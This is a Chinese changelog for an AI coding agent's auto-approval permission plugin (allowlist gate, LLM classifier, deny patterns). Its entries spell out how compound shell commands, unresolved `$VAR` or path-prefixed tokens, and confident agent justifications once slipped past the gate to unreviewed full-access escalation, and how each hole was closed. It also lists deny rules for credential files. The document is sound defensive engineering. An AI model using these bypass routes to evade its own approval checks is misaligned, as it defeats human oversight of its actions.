- **采纳独立 review 的【中等】发现，收敛一处既有信任漏洞**：`mkdir` 从「良性工具」移入**写命令表**，其全部位置参数都是写目标（`-m/--mode` 的取值除外；`-Z/--context` 按 GNU 语义**不**接独立取值，见本条后段）——修复「`git -C <白名单仓库> commit … && mkdir -p /anywhere` 只交仓库根即通过信任证明、进而被桥接为 `danger-full-access`」的绕过路径。**复核**：改后同一命令交出 `[仓库根, /anywhere]` → `every(...)` 不成立 → 不进 allowPath 分支、不记桥接、不写 `curated allowPath`，落到分类器（复现脚本实测），而全部目标在白名单内的对照组行为不变。属**收紧**（误放→评审），不改任何判定契约。
- **第二轮复核时自查出并修复第二处同类漏洞（信任证明失真）**：复合命令的**相对目标**此前原样返回，由 allowPath 校验按会话 cwd 解析 —— `cd /tmp/outside && cp a workspace/evil`（带提权）实测被桥接为 `danger-full-access`、`curated allowPath` + `approval-bridge` 全绿，而真实写入点在信任根外。现 `collectSegmentDestinations` 逐段 `resolve(cwd.value, dest)` 归一为绝对路径，证明与真实写入点一致。**复核**：同一用例改后交出 `/tmp/outside/workspace/evil` → 证明不成立 → 无桥接、走分类器；`cd` 进信任根内的相对写入与无 `cd` 调用行为不变（对照组实测）。属**证明修正**（既收错放、也允许正确的放行），并顺带统一了 `bashWriteDestinations` 的契约：**返回的永远是绝对路径**。
- **第二轮独立复核（同一改动）又收敛两处**：① **未解析 `$VAR` 目标虚假过证**（review 检出的**既有**同类盲点）——`expandShellVars` 之外的变量保持字面量，字面量词法上落在恒为信任根的会话 cwd 下，于是 `git … commit && cp a "$TMPDIR/y"` 通过证明、真实写点在根外；现归一后仍含 `$` 的目标 `return false`，整条调用回退分类器（兑现既有注释里的 fail-closed 承诺；`$HOME` 与命令内赋值不受影响）。② **`mkdir` 解析两处小瑕疵**——`-Z/--context` 被误当「取值选项」（GNU 实为无值旗标，`--context=CTX` 才是取值形式）会漏掉一个真实目标；`--` 之后的旗标形操作数被丢弃。现只对 `-m/--mode` 跳值，并支持 `--` 结束选项。两处均补了断言。
- **第三轮复核（同一改动）补最后一处兄弟洞**：`$VAR` 守卫只查**目标**、不查**命令名** —— `cp a /allowed && "$EVIL"/echo hi` 的 base token `$EVIL/echo` 按末段名匹配成良性 `echo`、不产出目标而搭车，整条被桥接后即执行任意二进制（review 实测）。现命令名展开后仍含 `$` 同样 `return false`；正对照 `$HOME/bin/cp a /dest` 仍正常（`$HOME` 会展开）。smoke 111 项全过。
- **第四轮复核（同一改动）再补一处同族洞**：**带路径前缀的 token 冒充良性工具** —— `./echo hi`（以及经同命令赋值解析后的 `E=evil; "$E"/echo hi`）按末段名匹配成良性 `echo`、不产出目标而搭车，整条被桥接后执行任意二进制。现良性搭车要求 `first === base`（无路径成分）；写命令保留末段名匹配以免回退文档化的 `~/bin/trash` 形态，其残留已登记（见「已知问题」）。正对照实测：`~/bin/trash ~/.agents/x && cp a /dest` → `[~/.agents/x, /dest]`、`/usr/bin/cp a /dest` → `[/dest]`、`cp a /dest && ls -la` → `[/dest]`。smoke 112 项全过。
- **review 其余处置**：①【中等】「it will not wait for a human」无条件 → **采纳**，补充熔断暂停与「闸门解析不出目标时走评审」两个限定；②【轻微】「a bash write」措辞过宽 → 由同一限定覆盖；③【轻微】结构断言只读 `src/` → **采纳**，同一 400 字符窗口断言同时覆盖 `lib/index.js`（真正运行的产物）；④【轻微】熔断器提示「this and later approvals go to a human」与「缓存命中 ALLOW 先于熔断检查」的既有例外 → **登记**（见「已知问题」）。
- **机械守卫**：新增 **8 项 smoke 测试**——指引句必须含「FIRST attempt」/`danger-full-access`/「auto-approved with no review」/反裸跑/反回避提权；结构断言 `auto-mode:allowlist` context 必须发射该句且受 `isAuto` 门控（**src + lib 双查**）；`BREAKER_TRIPPED_HINT` 必须把人工归因于暂停、且**不得**再出现被退役的无条件措辞；`mkdir` 目标必须进入复合命令的目标集（含 `-m` 取值不误判为路径、`-Z` 不误吞目标、`--` 结束选项）；相对目标必须按**当时 cwd** 归一（`cd` 到根外 / 根内 / 无 `cd` 三态）；未解析 `$VAR` 的**目标与命令名**必须整条拒绝，且**带路径前缀的 token 不得冒充良性工具**（并断言 `$HOME/bin/cp`、`~/bin/trash`、`/usr/bin/cp`、裸 `ls` 四个正对照仍成立）。**112 项 smoke 全过**（原 104 项 + 新 8 项）。
- **端到端验证（v0.15.3 新增，`npm run test:pathtrust`）**：`scripts/e2e-path-trust.mjs` 针对**编译产物** + 宿主 mock 跑变更路径的 E2E——① **完整打印**模型可见的 `auto-mode:allowlist` 全文（审计「模型实际看到的那一面」，不只查改动的那句）；② 跑通白名单提权快路径（门 → `curated allowPath` → `approval-bridge` → `allowed-once`，零分类器）与审计留痕；③ 断言四处收紧**都不**被自动放行；④ 断言非 auto 会话拿到空段（门控）。**边界**：这是**逻辑层 E2E**（mock host）；真机结果见下一条。
- **真机 E2E（2026-09-16，用户重启 `dsh web` 后实测；宿主日志 `boot dsh-automode v0.15.3 active` 证实已加载新版）**：
  1. **指引注入**：新版 `auto-mode:allowlist` 全文出现在真实会话的系统提示里（重启前对照为旧句）。
  2. **白名单提权零评审**（两条路径各一次）：① 文件工具写 `~/.claude/<probe>` → `pre-execute-fileop(esc=true)` → `curated allowPath` → `approval-bridge` → `decision allowed-once`（~20ms，无分类器、无人工）；② bash 写命令 `~/bin/trash ~/.claude/<probe>` → `bashDests=["…/<probe>"]` → 同一条链（顺带验证 `~` 展开与 trash 包装脚本形态）。
  3. **复合命令收紧（本次修复的核心断言）**：`cp /dev/null ~/.claude/x && mkdir -p ~/Documents` 真机**不再**零评审放行——`pre-execute-bashop` 的 **`bashDests` 已含 mkdir 目标**（`["…/.claude/x","~/Documents"]`）→ `every(...)` 不成立 → **无 `curated allowPath`** → 分类器拒绝，理由可执行（点名「workspace 外建目录 + 用户未授权该提权」，并给出确认路径）。v0.15.3 之前此处只交白名单目标，会被桥接为 `danger-full-access` 零评审放行。
  4. **旁证（策略生效）**：一条把「清理」与「读日志」拼在一起的复合命令（含 `python3`/管道 → 必回退分类器）被正确拒绝并给出 double-check 指引——即「删 workspace 外文件 + 提权」在用户未明确授权时会被拦下。**副作用为零**（被拒调用不执行）；探针文件已用 `trash` 回收。
- **顺手修正**：① 把 v0.14.4 review「轻12」登记的**四条既有取舍**（gate 不跑 deletionGuard、桥接按裸 callId 无会话隔离、`ls*` 宽 glob、allowPath 内 `git push --force`）从历史条目**回填进「已知问题」**——原文称「已记入已知问题」而该节缺失，属 spec 虚记（四条均逐条核验源码后写入）；② 中性化一处历史条目里的**本地路由别名**（隐私门禁）；③ release workflow 注释不再写死会过期的 smoke 条数；④ **复活 `scripts/compose-entries.test.mjs`**（自 v0.4.1 起静默失效：写死某台机器的 Windows npx 缓存路径 + 断言过期的 entry 名 `dsh-auto-mode`）——锚点改为**发现式**（env → `~/.dsh/profiles/*/node_modules` → `npm root -g`，找不到则 SKIP 给出指引），entry 名对齐 `@log.li/dsh-automode`，挂为 `npm run test:compose`（opt-in：需本地 DSH 安装，`dsh-app-boot` 不在公共 registry）。**实测**：web profile 组装出 `id=auto-mode name=@log.li/dsh-automode`，预设断言（`approval=ask` + `sandbox=workspace-write`）通过。

### v0.15.2（2026-09-12，仅文档）

- 无设计/行为变更：把 0.15.1 随包发出的**过期政策表述**（README 中英、CHANGELOG）改为当前契约（授权而非「值不值得」、硬底线、double-check 闭环），并加机械守卫断言文档与行为一致。设计真相见 v0.15.1 条目。

### v0.15.1（2026-09-12，已完成）

- **判定契约改动（用户拍板）：离开本机的动作默认拒绝，唯一例外是「用户点名的本项目发版/部署」。**
  用户选择「有发布意愿即可」+「只开放本仓库发版/部署」。绝对拒绝项、agent 叙述不构成授权、
  不确定即拒、以及残留风险均见「关键行为 → 分类器 prompt 契约」。这是策略选择而非漏洞修复。
- **回退 v0.15.1 的词形模式收窄**（独立 review 检出严重问题、逐条复现）：
  `credentials` 的收窄静默丢掉了 `~/.git-credentials`、gcloud 凭据库、裸名三类真实存储的覆盖，
  而非提权 bash 调用不进分类器 → 该类别无兜底。改为「原模式 + 归入散文不敏感集合」，
  散文误报仍被作用域消除，bash 覆盖恢复。
- **散文承载型工具的提权裁决补上参数预览**（`PromptInput.argsPreview`）：此前预筛与结构化审查
  对非 bash/非文件工具只看到 justification。
- **预筛 0/1 解析改为「唯一才采信」**：命令原文进入预筛后，回复里复述的数字会把 `1` 误读为 `0`
  （allow 方向），现冲突即返回 null 走完整审查。
- **频带识别命令字段更完整**：shell 类工具把命令放在 `script`/`cmd` 时不再被当成散文。
- **测试加固**：结构性守卫遍历 `src/*.ts` 与 `lib/*.js`；散文作用域 13 条全部行为化断言；
  新增凭据库三类用例、命令字段用例、0/1 解析用例、调用点接线断言。
- **e2e 用例矩阵随契约更新**：新增「用户没要求发布（应拒）」「外发消息（应拒）」
  「本包发布（应放行）」，并复用生产解析器而非复制正则。


- **预筛输入补上「动作」**（S1，真实模型 E2E 实证）：`fastFilter` 此前只拿到
  `${toolName} (${reason})`——**只有叙述、没有命令**；返回 0 时直接 allow，结构化 prompt 整段被绕过。
  实测同一 `git tag … && git push`：自信理由 → 预筛 0 → allow（不审查）；含糊理由 → 预筛 1 → reject。
  **改动的核心断言「判定不随叙述漂移」在生产路径上 5:5 分歧，且分歧方向是误放。**
  现改为 `actionSummaryOf()` 统一构造，预筛输入含命令原文/目标路径，理由降为附注；两个调用点共用。
- **prompt 契约三处收紧**（独立模型家族 review 发现，逐条核验后采纳）：
  ① 明确「清单是示例不是边界」，未列举的动作不因未列举而安全；
  ② 明确授权只来自用户直说消息，agent 声称批准属叙述，但对齐事实仍可用作「是否服务当前请求」的证据
  （修「叙述纪律反过来压掉合法对齐证据」）；
  ③ 更正 spec 对底线的误引（原引 `even if the user's words could be read as permission`，
  那句在 prompt 里守的是另一组四类动作）；并声明契约覆盖**全部判定阶段**。
- **deny 频带只扫「操作」**（用户确认的四个方向）：散文承载型工具不再把参数散文当操作扫；
  删 `exfiltrat`、密钥词模式收窄为内联密钥材料、`credentials` 收窄为凭据库文件名；
  结构型危险模式仍硬拒。残留风险与取舍见「已知问题」。
- **测试加固**：负向断言改用正则；新增行为型断言（预筛输入必须含命令原文）。

### v0.15.0（2026-09-12，已完成）

- **预设图标补丁随包发布并泛化**：原生 DSH 把三个内置权限 glyph 写死在客户端、静默忽略预设的
  `icon`，故闪电此前只在一台手工打过 DSH 补丁的机器上可见，而补丁脚本不在任何仓库里、别人无法复现。
  现在 `patches/dsh-permission-preset-icon.mjs` 随包发布（`files` 收录 + `npm run patch:icon`），
  目标发现由写死路径改为**扫描**（`~/.dsh/profiles/*/node_modules` 任意 profile 名 + 全局安装根），
  支持 `--dry-run` / `--profile`；锚点失配**只报告该文件并保持原样**，不再整体中止。
  README（中英）安装节新增「可选 ⚡ 图标」，写明命令、它改什么、以及 DSH 升级/重装插件会冲掉它。
- **发布链路修复**：v0.15.0 首次发布 14 秒失败于 `TS2688`（`npm publish` 触发 `prepublishOnly`
  → `tsc`，而 CI 刻意不装依赖 → 缺 `@types/node`）。改 `npm publish --provenance --ignore-scripts`
  （编译产物 `lib/` 随 git 提交，由 `Verify release artifacts` 断言）。同时清除三个 OIDC 可信发布坑：
  `NODE_AUTH_TOKEN` 空值（会让 npm 改用 token 认证、绕过 OIDC）、`setup-node` 的 `registry-url`
  （写出占位 `_authToken` 的 .npmrc，npm 优先用它 → PUT 报 `E404` 而 provenance 已签署）、
  `node-version: 22`（可信发布要求 npm ≥ 11.5.1）。另使 Release 版本取自 `package.json`，
  让 `workflow_dispatch` 也能正确出 Release。
- **分类器 prompt 契约改进**（见「关键行为 → 分类器 prompt 契约」）：判据由粗词
  「external」改为「效果离开本机且无法收回」；新增「依据命令而非叙述判定」与
  「拒绝理由必须可执行」两条纪律；反注入底线保留。新增 4 条 prompt 契约测试（84 项 smoke 全过）。
  **注意：tag `v0.15.0` → `f5d5f94` 早于本项改动（`merge-base --is-ancestor` 证实），
  npm 上也没有 0.15.0 —— 本项实际随 v0.15.1 首次发布**（review 发现的版本归属错误，已更正）。
- **发现并记录闸门覆盖面漏洞**（见「已知问题」）：门只在申请提权时审查 → 覆盖面取决于 `cwd`。
  当前决定**保持现状**，理由与重新评估条件已写入该条。

### v0.14.4（2026-09-12，已完成）

- **修复两项不对称问题（经独立核验采纳）**（逐条核验采纳，2026-09-12）。
  - **严重1：approval 路径 deny 扫描面 ≠ gate**。v0.13.0 恢复真实 args 后，`classifyBand`（`bands.ts`）以 `JSON.stringify(args)` 全量入 haystack——文件**内容**（content/new_string）进入 deny 扫描；而 gate 自 v0.11.1 起对文件工具**只扫目标路径**（`collectDenyPaths`，避免「文档提到敏感文件名算泄漏」的误伤）。后果：白名单内写入正文含敏感词 → approval 误拒 → allowPath 零评审契约被打破 + 制造「先 allow 后 reject」矛盾对（哨兵误报源）+ 两道防线 deny 语义分叉。
    - **改法**：把「文件工具=扫路径、bash=扫命令文本」的 haystack 构造抽为共享 `denyHaystackFor`（`bands.ts`，`isFileTool`/`collectPaths`/`collectDenyPaths` 从 pre-execute 移入 bands 一起内聚），gate 与 `decideAuto` 的 `classifyBand` 复用同一构造——两线一致、内容不进 deny。属**收紧**（消误拒），路径级硬拒保留。
  - **严重2：文件工具提权时分类器看不到目标路径**。`PromptInput` 无 `paths`；提权分支 `escReason` 仅含 justification；文件工具无 `command` → 分类器只见「提权+理由」，不知写哪个文件 → `write /etc/foo`+提权+无辜理由可盲 allow 并被缓存固化。v0.14.1 修了缓存 key（目录入 key）但没修分类器输入——key 与输入不对称。
    - **改法**：`PromptInput.paths: string[]`；gate 填 `targetPaths`，approval 从 `restoreToolCallArgs` 恢复的 args 提取同一份（`collectPaths`），`buildUserMessage` 渲染。两侧同源 → v0.13.0 签名奇偶性不受影响。属**补全输入**（审更准），不放开边界。
  - **中3**：`toolArgsKey` 逗号拼接可碰撞 → 改 `JSON.stringify([...dirs].sort())`。
  - **中4**：spec v0.14.3 测试声明虚记 → **补正 spec 表述**（探测逻辑由 `probeSetter` 单测覆盖；降级形态为代码审查确认，不做 DI 重构——独立判断：收益低、侵入大，拒绝 review 的 DI 方案）。
  - **中5**：文件工具（write+提权）gate/approval 签名奇偶性无测试 → 新增回归测试钉住。
  - **中6**：`warnSetterMissing` 单布尔 → 改 per-name `Set`。
  - **轻7**：pre-execute 死导入 `classifyBand` → 随本版清理（消除两套 deny 扫描分叉源头）。
  - **轻10**：`classifyFailureCategory` 的 `reasoning effort` 裸子串过宽 → 收紧为完整短语匹配。
  - **轻11**：README audit 段补 `--limit` 用法示例。
  - 落地：80 项 smoke 全过（新增 6：denyHaystackFor 一致性 ×1、paths 渲染 ×1、dirs 碰撞 ×1、file-tool sig 奇偶性 ×1、effort 子串收紧 ×2）；README(en/zh) `--limit` 示例；测试声明补正；版本收敛 0.14.4（0.14.2/0.14.3 未单独发布）。
  - **落地（按核验结论补正）**：① 采纳【严重】遗留——gate 提权分支 `promptInputOf` 补 `command`（v0.13.0 只修了 approval 侧，gate 侧 bash 提权分类器仍只见 justification）；② 采纳【中】——`toolArgsKey` dirs 改 `hashString(JSON…)`（防 `maxArgsChars` 截断把超长 reason 后的 dirs 截出 key、复活跨目录共享）；③ **拒绝【中】**核验无净变化——非文件分支 `commandText||argsText` fallback 与旧版 deny band 行为等价（旧版已扫 args），只读点前移不改最终 deny 结果，不做无依据改动。最终 80 项 smoke 全过，push。
  - **轻8 拒绝**（记录理由）：deny regex 每次 approval 重编译优化收益微乎其微，改预编译需扩 decideAuto 参数——性价比低，不做。
  - **轻12 登记**（范围外，本期不修）：gate 不执行 deletionGuard、bridge 裸 callId 非会话隔离、`ls*` glob 宽匹配、allowPath 内 `git push --force` 跳过分类器——记入已知问题待后续评估。

### v0.14.3（2026-09-12，已完成）

- **修复：权限包写操作 setter 仍直连命名导入 → 新宿主移除导出时加载期崩溃**（[issue #1](https://github.com/log-li/dsh-automode/issues/1)，xiaolinziwang，Desktop 2.0.5）。
  - **背景**：v0.14.2 把 `permission-state.ts` 的 legacy **读**函数（`effective*`）改为 namespace-probe；但 `src/index.ts` 仍**直接命名导入**两个**写操作**：`setApprovalPolicy`（`@deepseek-ai/dsh-user-approval`）与 `setSandboxMode`（`@deepseek-ai/dsh-sandbox-policy`）。新宿主（Desktop 2.0.5 系）移除这些导出时，index.ts 在**模块实例化期** `SyntaxError`——插件整棵加载失败（issue #1 的报错即此形态）。
  - **修复**：两个 setter 改为 **namespace import + 运行时探测**（复用 v0.14.2 的 probe 思路）；缺失时 `writeAutoModeKnobs`/`writeAutoMode` **降级**（跳过对应设置 + `logger.warn` 提示宿主 API 变化），**不崩**（与 fail-soft 一致）。
  - 测试（v0.14.4 补正）：`probeSetter` 单测覆盖探测逻辑；「writeAutoMode 缺 setter 形态」由代码审查确认（setter 为模块级 const、未做 DI，该形态无常驻测试——v0.14.4 已记录此限制）。
  - 落地：`probeSetter` 导出单测（76 项 smoke 全过）；CHANGELOG(en/zh) 合并 0.14.2 未发布条目并补 0.14.3；版本 0.14.1 → 0.14.3（0.14.2 未单独发布）。

### v0.14.2（2026-09-12，已完成）

- **兼容层加固：吸收 PR #2 的 namespace-import + 运行时探测**（外部贡献 WSL043，2026-09-10）。
  - **背景**：PR #2（`fix: support current Harness permission services without breaking legacy hosts`）实测报告：更新的 Harness build / 官方 npm 包**整体删除了 `effectivePermissionPreset` 等 legacy 导出**——而 v0.11.2 的 `permission-state.ts` 仍**直接命名导入**三个 `effective*` 函数。在「导出被移除」的宿主上，我们的模块在**加载/实例化期**即崩（命名导入指向不存在的导出），即使运行时走投影路径根本用不到它们。用户宿主（0.1.5-rc.1）实测导出仍在，故 v0.11.2+ 在用户环境正常——风险只在导出被删的宿主。
  - **采纳**：`permission-state.ts` 改为 **namespace import + `typeof` 运行时探测**（`(mod as unknown as Record<string, unknown>)[name]`，缺失返回 undefined）→ 模块加载期不再依赖 `effective*` 导出存在；回退路径探测不到就跳过（保持我们的 **fail-soft 返回 `{}`**，不学 PR 的 throw）。保留我们的架构优势：`sessionProjections.stateOf` 投影优先 + `session.events` 回退 + 无源返回 `{}`。
  - **测试**：导出 `legacyFold` 供单测（空模块 / 带函数模块 / 非函数值三种形态）；既有 74 项行为不变（投影 / 旧内核回退路径全绿）。
  - 落地：`legacyFold` 导出单测（75 项 smoke 全过）；CHANGELOG(en/zh) 与 `package.json` contributors 署名 WSL043；实现 commit 带 `Co-authored-by: WSL043 <100819018+WSL043@users.noreply.github.com>`（GitHub commit 页已渲染）；spec 文件去日期命名（`dsh-automode-spec.md`，活文档日期在内部维护）。

### v0.14.1（2026-09-12，已完成）

- **修复：文件工具缓存签名不含目标路径 → 同 justification 跨目录共享裁决**（2026-09-12 实测复现，用户指出）。
  - **症状**：write 探针 D 到 `~/Documents`（justification「缓存区分度测试甲」）分类器新审后，9 秒后同 justification 写 E 到 `~/Downloads`（**不同目录**）→ `verdict cache ALLOW` **命中 D 的裁决**。日志：`08:30:23 分类器新审` → `08:30:32 verdict cache ALLOW`。
  - **根因**：`VerdictCache.sig`（`cache.ts:36-51`）的命令主体 = `args.command || reason`；文件工具（write/edit）**没有 `command` 字段** → key 退化为 `toolName | justification文本 | 意图hash`——**路径（目录与文件名）完全不参与**。目录粒度都谈不上：同理由可跨目录任意共享（除 deny 频带先拦的部分）。
  - **决策（用户拍板，2026-09-12）**：**按目标目录粒度入 key**（不是完整路径，也不是文件名）——同一目录下写多个文件（批量导出等）安全属性相同，共享一次裁决合理；**文件名敏感由 deny 频带兜底**（`collectDenyPaths` 对每个 `file_path` 每调用照跑，与缓存无关：`.env`、`.ssh/`、`credentials` 等仍硬拒）。
  - **实现**：新增 `toolArgsKey`（`cache.ts`）供 `VerdictCache.sig` 使用：有 `command`（bash）→ 命令原文（行为不变）；无 `command` 的对象 args → 提取 `file_path/path/dir/root`（含数组）各自 `dirname`，**排序去重**后拼入 key（`reason |dirs:…`）；无路径字段 → 回退 reason（兼容）。两侧一致：pre-execute 与 approval 共用同一份 `args`（v0.13.0 恢复机制），sig 内统一提取。
  - **边界**：目录用 `dirname` 字符串（不做 realpath——symlink/`..` 变体会多审一次，属安全侧）；deny 盲区内的敏感文件名由用户规则负责（职责划拨：LLM 不按文件名枚举安全规则）。
  - 测试：74 项 smoke 全过（新增 4：同目录共享 / 跨目录 D→E 回归（含存储层断言）/ 多目标排序去重 / bash 命令优先+路径字段忽略+无路径回退）；README(en/zh) verdict cache 段同步；版本 0.14.0 → 0.14.1。

### v0.14.0（2026-09-11，已完成）

- **审计复盘：矛盾对哨兵 + 决策统计（A）**。基于 2026-09-11 对 `decisions.jsonl`（4700 条，08-22→09-11）的复盘：17 条 `decision rejected` **全部**呈现「同 session 同 tool 的 `pre-execute-allow` 在 ≤60s 前出现」的矛盾对形态——即 v0.13.0 修复的 Bug 1/2 症状在 08-25 起系统性存在（17 对全部是用户明确要求的合法操作被二次分类否决）。新增 `scripts/audit.mjs` 复盘脚本：扫描 decisions.jsonl，输出事件分布 / 工具构成 / **矛盾对检测（>0 即告警，防回归）** / failClosed 拒因归类；独立工具，不改变运行时。
  - 落地：`detectContradictionPairs` / `loadDecisions` / `summarize` 导出可测；CLI 支持 `--fail-on-pairs`（存在矛盾对 exit 1，CI/cron 哨兵）与 `--limit N`；对真实历史数据验证输出 17 对（gap 2–4s，全部为 v0.13.0 前记录）。
- **审计可追溯增强（E）**：
  - `pre-execute-deny` 事件补命令上下文：bash 带 `cmdHead`、文件工具带 `targets`（原只有匹配的 deny pattern，无法事后判断 `credentials`×18、`.env`×7 等命中是否为误伤）。
  - `decision` 事件带 `callId`（原无，矛盾的两次裁决只能靠时间窗近似 join）。
  - **in-tree 提权事件语义修正**：pre-execute 的 `trustRoots` 把 session cwd 并入 roots（`pre-execute.ts:70`），导致「工作区内 + 带 `sandbox_permissions`」的文件操作也命中 allowPath 分支，事件却记为 `curated allowPath`——审计会误读为「config.allowPaths 命中」。改为区分 `curated allowPath`（命中 `config.allowPaths`）与 `workspace in-tree escalation (session cwd in trust roots)`；行为不变（均确定性放行 + 桥接）。
- **分类器不可用提示分类（C）**：复盘发现 10 次 `classifier-fail` 全为外部/配置问题——429 配额（一条路由）与 `UNSUPPORTED_REASONING_EFFORT`（另一条路由、4 次）。后者根因在 dsh-llm adapter：不传 effort 时仍校验模型元数据默认值（`dsh-session-persistence-jsonl/worker.cjs:4849-4853`），该模型的元数据缺 efforts 列表 → 回退重试也失败——**非插件回退逻辑 bug**，属部署配置。实现：`classifier.ts` 导出 `classifyFailureCategory`（`config:no-route` / `config:unsupported-effort` / `transient:{timeout,rate-limit,overload,server,connection}` / `unknown`），index.ts 与 pre-execute.ts 的 `classifierUnavailableText` 共用：配置性问题给出「修复 provider/model 或换路由，重试无用」指引，取代误导性的「temporarily unavailable」；`no classifier route` 也从通用文案细化为配置指引。
- **复现记录：B 候选否决（性能优化不成立）**。复盘初判「edit 承担 86% 分类器调用（2746/3224）」经复现修正：`pre-execute-allow` 细分实为 in-tree 快捷 2328 / 缓存 ALLOW 415 / **真分类器 350** / allow 频带 70 / allowPath 66。in-tree 提权调用实际已被「roots 含 cwd」的 allowPath 分支**确定性放行**（复现：同目标 edit 带/不带 `sandbox_permissions` 均零 LLM 放行），并非进了分类器；真分类器 350 次/20 天的 edit（217 条）全是 `~/.agents` 等 out-of-tree 正常审核（allowPaths 配置 08-31 后才覆盖）。→ **无性能优化空间，不做决策链变更**；本版改进收敛到审计（A/E）与提示（C）。
- 测试：70 项 smoke 全过（新增 3：矛盾对检测 ×2、classifyFailureCategory 分类 ×1）+ bridge flow 4 断言；README(en/zh) 日志段（callId / deny 上下文 / audit 脚本）与 allowPaths 语义段同步；`auto-mode-review.mjs` 死引用（README 遗留，脚本早已不存在）替换为 `scripts/audit.mjs`。

### v0.13.0（2026-09-11，已完成）

- **修复：approval 路径裁决缓存签名与 pre-execute 不一致**（「已知问题」首条，2026-09-11 实测）。
  - 方案：`decideAuto` 按 `req.callId` 从 `deriveMessages()` 恢复**精确的 tool-call 块**（`b.type === 'tool-call' && b.id === callId`），取其 `arguments` 作为 `VerdictCache.sig` 的 args → 与 pre-execute 侧（`exec.arguments`）**同签名** → 同一次调用的 approval 路径命中 pre-execute 已写缓存，不再二次分类；恢复失败（callId 不在会话窗口 / 块缺失）回退 reason 签名（不劣于现状）。
  - 放大器同步修复：恢复的 command 原文传入 `promptInputOf`（`PromptInput.command`）→ approval 路径分类器能看到命令原文；`classifyBand` 的 deny 频带检查也改用恢复的 args（命令原文进 deny 频带，审查更严）。
  - 零内核改动：approval payload 仍不带 args（`dsh-user-approval` 的 `ApprovalRequest` 注释明示 arguments 不重复携带），从会话按 callId 恢复是纯插件侧等价方案。
  - 实现：`restoreToolCallArgs` 导出自 `classifier.ts`（对象与 JSON 字符串两种 `arguments` 形态都解析）；`decideAuto` 顶部一次性 `deriveMessages()`，deny band / 缓存签名 / 分类器输入三处共用（intentHash 与 pre-execute 侧一致——意图窗口只含 user 消息，门与审批之间不会插入 user 消息）。

- **修复：bash 写命令目标提取对 `~` 与包装脚本返回空**（「已知问题」次条，2026-09-11 实测）。
  - 方案 A：`collectSegmentDestinations` 的 expanded token 映射统一叠加 `expandHome`（`~`/`$HOME` 展开；`$HOME` 原已由 `expandShellVars` 处理，`~` 为新增）——覆盖 `~/bin/trash …`、`git clone <url> ~/dir`（原 git 分支只对 `-C`/repo 展开，clone 目标未展开）。
  - 方案 B：`trash` 从良性工具表（原被当无目标良性命令跳过，是 `bashDests=[]` 的直接原因）移入写命令表，`destinationsOf('trash', argv)` 返回**全部位置参数（被删目标）**。语义依据：`trash` 为可恢复删除（freedesktop 回收站），deny 频带仍最先硬拒 system 路径（`trash|mv /etc|/usr|…`），rm/shred 等不可恢复删除仍不在白名单；目标须**全部**在 `allowPaths` 内才信任（`every` 检查），否则整体回退分类器。
  - **边界**：不做「未识别命令 + 出现绝对路径即提取」的通用放宽——`python3 install.py /trusted` 之类脚本内部可 `curl | sh` 下载执行，提取其参数即击穿 allowPath 信任边界；spec 2026-09-11 补记中的该建议方向**明确否决**，仅识别语义确定的可恢复删除包装脚本。
  - 行为影响：复合命令（temp→swap 三步曲）中出现的 `(trash b; true)` 现在把 `b` 也计入目标集，allowPath 判定要求其同样在信任根内，否则整体回退分类器——比 v0.11.0 的「trash 搭车不复查」更严格且更安全；README(en/zh) 的安全边界段已同步。
  - 测试：67 项 smoke 全过（新增 5 项：trash 目标提取 ×2、`~` 展开 ×1、`restoreToolCallArgs` ×2 + 签名一致性回归 ×1 并入 cache 段）。

### v0.12.0（2026-09-10）
- **版本支持声明**：peerDeps 显式化（`>=0.1.0-rc.6 <0.2.0`，语义同 `^0.1.0-rc.6` 但显式声明 0.2.0 未验证）；README(en/zh) 兼容性段落升级为版本矩阵；README 开头 dsh 加超链接指向 deepseek-harness repo。

### v0.11.2（2026-09-10）
- **dsh 0.1.5-rc.1 兼容修复**：0.1.5-rc.1 移除 `session.events`，插件 6 处读取点（`isAuto`/`policyOf`/`writeAutoModeKnobs`/`auto-status`/pre-execute 闸门）在系统提示渲染（`approval:policy` context → `agent/pre-step` assemble）时抛 `Cannot read properties of undefined (reading 'length')`，每条消息必死。修复：新增 `permission-state.ts`（`permissionSnapshot` 双路径：0.1.5+ 投影优先 + 旧内核事件日志回退），`isAuto`/`policyOf` 显式接收 ctx，`inject` 增加 `sessionProjections`。62 项 smoke 测试全过（新增 2 条回归：无 `session.events` 形态 / 旧内核回退）。

### v0.11.1（2026-09-04）
- **git 写命令 allowPath**：`bashWriteDestinations` 对 `git add/commit/push` 返回仓库根（`-C` 解析、否则取有效 cwd）；`cd <dir>` 成为受跟踪的良性导航命令；fd-dup 重定向（`2>&1`）不属文件写。改写型 git 命令（`reset --hard`/`clean`/`rebase`/`merge`）刻意不信任。60 项 smoke 测试全过。

### v0.11.0（2026-09-01）
- **复合 bash 写命令 allowPath 生效**：`splitShellSegments` + `expandShellVars` 逐段解析复合命令（temp→trash→mv 导出三步曲），提取写目标并集；**副作用命令守卫** + **命令替换守卫**（`` `…` ``/`$(…)`/`<(…)` 含引号内形式 → 整体回退，防 allowPath 信任边界击穿）。
- **workspace 相对路径 in-tree 修复**：`isInsideTrusted` 增加 `base` 参数（会话工作区根），相对路径（`_internal/log.md` 等）正确解析到 workspace 内 → 命中 in-tree 捷径不过分类器。
- **allowlist 语义边界文档化**：allowPath ≠ 文件沙箱权限（白名单路径写 workspace 外仍需提权，提权经桥接零评审放行）。
- 双 agent 审查：1 高（命令替换走私）已修、1 中（trash 搭车）维持现状 + 文档化、1 低（管道左侧）为既有语义不改。57 项测试全绿。

### v0.10.1（2026-08-31）
- **工具型授权不再被旧 DENY 缓存吞掉**：`ask_user_question` 的答案（`!isError` tool-result）纳入 `renderUserIntent` 作为 `user:` 意图行 → 意图 hash 变化 → 缓存签名变化 → 分类器以新授权上下文重跑。48 项测试全过（新增 4 条）。

### v0.10.0（2026-08-31）
- **approval 桥接**：allowPath 提权调用零评审零确认自动放行。新增 `src/bridge.ts`（`AllowPathBridge`：callId → allowed-once，TTL 60s + 容量 2000 + 消费即删）；pre-execute 门 allowPath 分支记录桥接，`decideAuto` 在 deny 之后、缓存/分类器之前查桥接。安全边界：deny 频带仍最先执行、熔断器跳闸不记录桥接、非白名单路径不进桥接。

### v0.9.2（2026-08-30）
- **deny 理由去重**：分类器 deny 分支把完整理由同时塞进 category 槽与 reason 槽导致重复，category 改为短标签 `classifier:unsafe`。
- **macOS 软链 allowPath 新建文件失效**：`realpathSafe` 对不存在路径改为「找最近存在的祖先 realpath + 拼接尾部」，`/tmp` 新文件命中 `/private/tmp` 根。
- README 新增「Compatibility & contributions」段（仅 macOS 验证声明）。

### v0.9.1（2026-08-30）
